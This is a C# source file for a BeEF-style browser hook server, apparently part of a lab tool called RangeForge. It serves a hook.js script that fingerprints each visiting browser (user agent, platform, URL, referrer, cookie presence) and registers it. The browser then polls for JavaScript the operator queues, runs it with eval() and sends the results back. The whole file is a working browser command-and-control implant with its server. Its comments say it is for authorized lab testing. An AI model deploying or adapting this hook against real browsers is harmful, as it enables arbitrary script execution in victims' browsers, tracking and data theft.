using System.Collections.Concurrent;
using System.Net;
using System.Text;
using System.Text.Json;

namespace RangeForge.Execution.Beef;

/// <summary>A browser that has loaded the hook and is beaconing to the server.</summary>
public sealed class HookedBrowser
{
    public string Id { get; init; } = "";
    public string Ip { get; set; } = "";
    public string UserAgent { get; set; } = "";
    public string Platform { get; set; } = "";
    public string Url { get; set; } = "";
    public string DetailsJson { get; set; } = "";
    public DateTime FirstSeen { get; set; } = DateTime.Now;
    public DateTime LastSeen { get; set; } = DateTime.Now;
    internal readonly List<BeefCommand> Commands = new();
    public bool Online => (DateTime.Now - LastSeen).TotalSeconds < 30;
    /// <summary>Snapshot of commands issued to this browser (for the panel history).</summary>
    public IReadOnlyList<BeefCommand> History { get { lock (Commands) return Commands.ToList(); } }
}

public sealed class BeefCommand
{
    public string CmdId { get; init; } = Guid.NewGuid().ToString("N")[..8];
    public string Module { get; init; } = "";
    public string Js { get; init; } = "";
    public bool Delivered { get; set; }
    public string? Result { get; set; }
}

/// <summary>
/// Lightweight BeEF-style hook server. Serves hook.js to (authorized-lab) browsers, which
/// register and poll for commands; the operator queues JS modules and results return here.
/// Loopback-only by default; LAN bind is opt-in (and may need an admin URL ACL).
/// Authorized testing in your own lab only.
/// </summary>
public sealed class BeefServer
{
    private HttpListener? _listener;
    private CancellationTokenSource? _cts;
    private int _port;
    private string _base = "";

    public ConcurrentDictionary<string, HookedBrowser> Sessions { get; } = new();
    public bool IsRunning => _listener != null;
    public string HookUrl => $"{_base}/hook.js";

    public event Action<HookedBrowser>? OnHook;
    public event Action<HookedBrowser>? OnUpdate;
    public event Action<HookedBrowser, BeefCommand>? OnResult;

    public void Start(int port, bool bindLan = false)
    {
        Stop();
        _port = port;
        var host = bindLan ? "+" : "localhost";
        _base = $"http://{(bindLan ? LocalIp() : "localhost")}:{port}";
        _listener = new HttpListener();
        _listener.Prefixes.Add($"http://{host}:{port}/");
        _listener.Start();
        _cts = new CancellationTokenSource();
        _ = AcceptLoop(_cts.Token);
    }

    public void Stop()
    {
        try { _cts?.Cancel(); _listener?.Stop(); _listener?.Close(); } catch { }
        _listener = null; _cts = null;
    }

    public string QueueCommand(string sessionId, string module, string js)
    {
        var cmd = new BeefCommand { Module = module, Js = js };
        if (Sessions.TryGetValue(sessionId, out var s))
            lock (s.Commands) s.Commands.Add(cmd);
        return cmd.CmdId;
    }

    private async Task AcceptLoop(CancellationToken ct)
    {
        while (!ct.IsCancellationRequested && _listener != null)
        {
            HttpListenerContext ctx;
            try { ctx = await _listener.GetContextAsync(); }
            catch { break; }
            _ = Task.Run(() => Handle(ctx));
        }
    }

    private async Task Handle(HttpListenerContext ctx)
    {
        try
        {
            var req = ctx.Request;
            var resp = ctx.Response;
            resp.AddHeader("Access-Control-Allow-Origin", "*");
            resp.AddHeader("Access-Control-Allow-Headers", "*");
            resp.AddHeader("Access-Control-Allow-Methods", "GET,POST,OPTIONS");
            if (req.HttpMethod == "OPTIONS") { resp.StatusCode = 204; resp.Close(); return; }

            var path = req.Url!.AbsolutePath;
            var ip = req.RemoteEndPoint?.Address.ToString() ?? "";

            switch (path)
            {
                case "/hook.js": await WriteText(resp, HookScript(), "application/javascript"); break;
                case "/test": await WriteText(resp, $"<html><body><h2>RangeForge hook test</h2><script src=\"/hook.js\"></script></body></html>", "text/html"); break;
                case "/beef/register": await Register(req, resp, ip); break;
                case "/beef/poll": Poll(req, resp); break;
                case "/beef/result": await Result(req, resp); break;
                default: resp.StatusCode = 404; resp.Close(); break;
            }
        }
        catch { try { ctx.Response.Abort(); } catch { } }
    }

    private async Task Register(HttpListenerRequest req, HttpListenerResponse resp, string ip)
    {
        var body = await ReadBody(req);
        string ua = req.UserAgent ?? "", platform = "", url = "", details = body;
        try
        {
            using var doc = JsonDocument.Parse(body);
            if (doc.RootElement.TryGetProperty("details", out var d))
            {
                details = d.GetRawText();
                platform = Str(d, "platform"); url = Str(d, "url");
                if (d.TryGetProperty("ua", out var uaEl)) ua = uaEl.GetString() ?? ua;
            }
        }
        catch { }

        var id = Guid.NewGuid().ToString("N")[..12];
        var hb = new HookedBrowser { Id = id, Ip = ip, UserAgent = ua, Platform = platform, Url = url, DetailsJson = details };
        Sessions[id] = hb;
        OnHook?.Invoke(hb);
        await WriteText(resp, JsonSerializer.Serialize(new { id, interval = 3000 }), "application/json");
    }

    private void Poll(HttpListenerRequest req, HttpListenerResponse resp)
    {
        var id = req.QueryString["id"] ?? "";
        if (!Sessions.TryGetValue(id, out var s)) { resp.StatusCode = 404; resp.Close(); return; }
        s.LastSeen = DateTime.Now;
        OnUpdate?.Invoke(s);
        List<object> pending = new();
        lock (s.Commands)
            foreach (var c in s.Commands.Where(c => !c.Delivered))
            { c.Delivered = true; pending.Add(new { cmdId = c.CmdId, js = c.Js }); }
        _ = WriteText(resp, JsonSerializer.Serialize(pending), "application/json");
    }

    private async Task Result(HttpListenerRequest req, HttpListenerResponse resp)
    {
        var body = await ReadBody(req);
        try
        {
            using var doc = JsonDocument.Parse(body);
            var id = Str(doc.RootElement, "id");
            var cmdId = Str(doc.RootElement, "cmdId");
            var result = Str(doc.RootElement, "result");
            if (Sessions.TryGetValue(id, out var s))
            {
                BeefCommand? cmd;
                lock (s.Commands) cmd = s.Commands.FirstOrDefault(c => c.CmdId == cmdId);
                if (cmd != null) { cmd.Result = result; OnResult?.Invoke(s, cmd); }
            }
        }
        catch { }
        resp.StatusCode = 200; resp.Close();
    }

    // hook.js — registers the browser, then polls for commands and returns results.
    public string HookScript() => """
(function(){
  var C="__BASE__", id=null;
  function post(p,d,cb){var x=new XMLHttpRequest();x.open("POST",C+p,true);x.setRequestHeader("Content-Type","text/plain");x.onreadystatechange=function(){if(x.readyState==4&&cb)cb(x.responseText,x.status);};x.send(JSON.stringify(d));}
  function get(p,cb){var x=new XMLHttpRequest();x.open("GET",C+p,true);x.onreadystatechange=function(){if(x.readyState==4&&cb)cb(x.responseText,x.status);};x.send();}
  var det={ua:navigator.userAgent,platform:navigator.platform,lang:navigator.language,screen:screen.width+"x"+screen.height,url:location.href,referrer:document.referrer,cookies:!!document.cookie};
  function reg(){post("/beef/register",{details:det},function(r){try{id=JSON.parse(r).id;}catch(e){}setTimeout(poll,1000);});}
  function poll(){if(!id){reg();return;}get("/beef/poll?id="+id,function(r,st){
    if(st==404){id=null;setTimeout(poll,3000);return;}          // session dropped -> re-register (keep-alive)
    try{var cs=JSON.parse(r);for(var i=0;i<cs.length;i++){(function(c){var __rf=function(v){post("/beef/result",{id:id,cmdId:c.cmdId,result:String(v)});};var res;try{res=String(eval(c.js));}catch(e){res="ERR: "+e;}post("/beef/result",{id:id,cmdId:c.cmdId,result:res});})(cs[i]);}}catch(e){}
    setTimeout(poll,3000);});}
  reg();
})();
""".Replace("__BASE__", _base);

    // ---- helpers ----
    private static string Str(JsonElement e, string k) => e.TryGetProperty(k, out var v) ? (v.ValueKind == JsonValueKind.String ? v.GetString() ?? "" : v.ToString()) : "";
    private static async Task<string> ReadBody(HttpListenerRequest req)
    { using var r = new StreamReader(req.InputStream, req.ContentEncoding); return await r.ReadToEndAsync(); }
    private static async Task WriteText(HttpListenerResponse resp, string text, string ctype)
    {
        var b = Encoding.UTF8.GetBytes(text);
        resp.ContentType = ctype; resp.ContentLength64 = b.Length;
        await resp.OutputStream.WriteAsync(b);
        resp.Close();
    }
    private static string LocalIp()
    {
        try
        {
            using var s = new System.Net.Sockets.Socket(System.Net.Sockets.AddressFamily.InterNetwork, System.Net.Sockets.SocketType.Dgram, 0);
            s.Connect("8.8.8.8", 65530);
            return (s.LocalEndPoint as IPEndPoint)?.Address.ToString() ?? "localhost";
        }
        catch { return "localhost"; }
    }
}
